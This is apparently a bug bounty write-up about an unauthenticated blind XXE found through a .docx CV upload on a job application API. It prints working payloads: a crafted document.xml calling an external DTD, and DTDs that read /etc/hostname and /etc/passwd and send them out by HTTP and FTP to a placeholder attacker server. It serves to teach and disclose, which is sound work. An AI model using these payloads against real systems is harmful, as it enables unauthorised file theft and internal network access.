# How a CV Upload Let Me Read Files From the Server (Unauthenticated XXE)

- **Source URL:** https://medium.com/@abdulluuuu/how-a-cv-upload-let-me-read-files-from-the-server-unauthenticated-xxe-5329a15695da
- **Fetched from:** https://medium.com/feed/@abdulluuuu
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15046 (id 15046)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### From a simple “Apply for this job” form to SSRF and local file read

Hi everyone!

I hope you are all doing well.

Today I want to share one of my favorite bugs. It is an **XXE** that I found in a job application form. No account, no login, no victim. Just a CV file.

The program is on YesWeHack and it’s a private program, so I will call it **target.com** in this write-up.

### First of all, what is XXE?

- **XML** is a text format for data. It looks a bit like HTML.
- XML has a feature called **entities**. An entity is like a variable. You define it once and then use it.
- An **external entity** is an entity that gets its value from somewhere else, like a URL or a file on the server:

\<!ENTITY secret SYSTEM "file:///etc/passwd">

If the server reads this XML and the parser is not configured safely, the server will **open that file or that URL for you**. That is **XXE (XML External Entity)**.

With XXE you can usually do two things:

1. Make the server send requests to any URL you want → **SSRF**
2. Make the server read its own files and send them to you → **Local File Read**

### And what does a Word file have to do with XML?

This is the fun part. A .docx file is **just a ZIP file** full of XML files.

Try it yourself: rename cv.docx to cv.zip and open it. You will see something like this:

cv.zip

├── \[Content\_Types\].xml

├── \_rels/.rels

└── word/

└── document.xml ← the text of your document lives here

So if a website accepts a .docx file and then **reads the text inside it**, it is parsing XML. And when there is XML, there can be XXE.

### Finding the bug

I was testing the job board of the target. On every job page there is an **“Apply”** form: name, email, phone, and **upload your CV**.

I filled the form and caught the request in Burp. It looked like this (I shortened it):

POST /apply HTTP/1.1

Host: api.target.com

Content-Type: application/json

```
{
  "firstName": "test",
  "lastName": "test",
  "email": "test@mymail.com",
  "job": "<job id>",
  "cvFile": "UEsDBBQABgAIAAAAIQ...",
  "cvName": "cv.docx"
}
```
Two things caught my eye:

- The CV is sent as **base64** inside cvFile. So I fully control the file bytes.
- I did **not need an account**. Any new email works, and the server answers 201 Created.

Now the question was: *does the server just store the file, or does it read what is inside?*

Job websites usually **parse** CVs to get your name, skills, and experience automatically. So I guessed there is a CV parser somewhere behind this API.

### Test 1: Will the server call me?

I made a very small .docx and changed word/document.xml to this:

\<?xml version="1.0" encoding="UTF-8" standalone="yes"?>

\<!DOCTYPE w:document \[

\<!ENTITY % stage1 SYSTEM "https://MY-WEBHOOK-URL/">

%stage1;

\]>

\<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">

\<w:body>\<w:p>\<w:r>\<w:t>YWH Bug Bounty\</w:t>\</w:r>\</w:p>\</w:body>

\</w:document>

Simple idea: *“Hey parser, go and load this URL.”*

I zipped it again, encoded it to base64, put it in cvFile, and sent the request.

Response: 201 Created. And… nothing.

My webhook was empty. I almost moved on.

But I remembered that CV parsing is often done **in the background** (async), not during the upload request. So I waited.

**About 3 minutes later**, my webhook got this:

GET /

User-Agent: Java/21.0.x

From: \<target IP>

GET /

User-Agent: Java/1.8.0\_181

From: \<another target IP>

Two requests! From **two different servers**, both with a Java User-Agent. One of them was running **Java 8 from 2018**, which is very old. 👀

So the parser was loading my URL. **SSRF confirmed.**

***Tip:*** *when you test uploads, don’t give up after 10 seconds. Leave your listener open for at least 10 minutes. Many bugs live in background jobs.*

I also noticed that the server **kept calling my webhook again and again**, every 1–2 minutes. The parser was re-reading all stored CVs in a loop. So one upload = many callbacks.

### Test 2: Can I read files?

SSRF is nice, but I wanted more. Can I read files from the server?

The problem: this is **blind** XXE. The server never shows me the parsed text. So I need the server to **send the file content to me**.

The classic trick is an **external DTD** in two steps:

**Step 1.** The CV (same as before) loads a file from my server.

**Step 2.** On my server, I put this DTD file:

\<!ENTITY % file SYSTEM "file:///etc/hostname">

\<!ENTITY % eval "\<!ENTITY % exfil SYSTEM 'https://MY-WEBHOOK-URL/?d=%file;'>">

%eval;

%exfil;

In easy words:

1. %file = read /etc/hostname from the server.
2. %eval = build a new URL with the file content inside it.
3. %exfil = visit that URL.

So the server reads its own file and then **sends it to me inside the URL**.

I uploaded the CV, waited a few minutes, and got:

GET /?d=999701bxxxxx     User-Agent: Java/21.0.x

GET /?d=31504039xxxx User-Agent: Java/1.8.0\_181

Those are the **hostnames of the two parser servers** (they look like Docker container IDs). **Local file read confirmed!**

I also read a few other small files, like /proc/sys/kernel/random/boot\_id. The two servers gave two different values, so I knew they were really two different machines.

### Problem: files with many lines

When I tried /etc/passwd, nothing came back.

The reason is simple: /etc/passwd has **many lines**, and a new line inside a URL breaks it. So the HTTP request fails and the parser stops.

The fix is an old trick: use **FTP** instead of HTTP. The Java FTP client takes the path and sends it to the server folder by folder (with CWD commands). So the file content arrives in pieces.

I changed one line in my DTD:

\<!ENTITY % eval "\<!ENTITY % exfil SYSTEM 'ftp://MY-SERVER:443/%file;'>">

and ran a small fake FTP server on my VPS that just logs everything.

A few minutes later, my FTP server printed:

connection from \<target IP>

USER anonymous

PASS Java1.8.0\_181@

TYPE I

CWD root:x:0:0:root:

CWD root:

CWD bin

If you join the pieces, you get the first line of /etc/passwd:

root:x:0:0:root:/root:/bin/bash

*I stopped here. I did* ***not*** *try to read passwords, keys, or any user data. The goal was only to prove the bug, and the program rules ask you not to touch real data.*

### Why is this bad?

- **No login needed.** Anyone on the internet can upload a CV to the public apply form.
- **No user interaction.** Nobody needs to click anything.
- **SSRF from inside the company network.** The parser can reach internal services that are not public.
- **Read files from the server.** Config files, tokens, and secrets that are on one line can be read fully.
- **It repeats by itself.** The parser re-reads stored CVs in a loop, so the payload keeps firing.

Severity: **High (CVSS 7.5)**.

That’s it! I hope you learned something new from this write-up.

*Small note: Medium’s firewall blocks XXE payloads, so there is an invisible character after the “\<” in the payloads above. If you copy them, delete and retype the “\<”.*

If you have any questions, feel free to ask me on X: **Abdulluuuu**

Thank u 👾
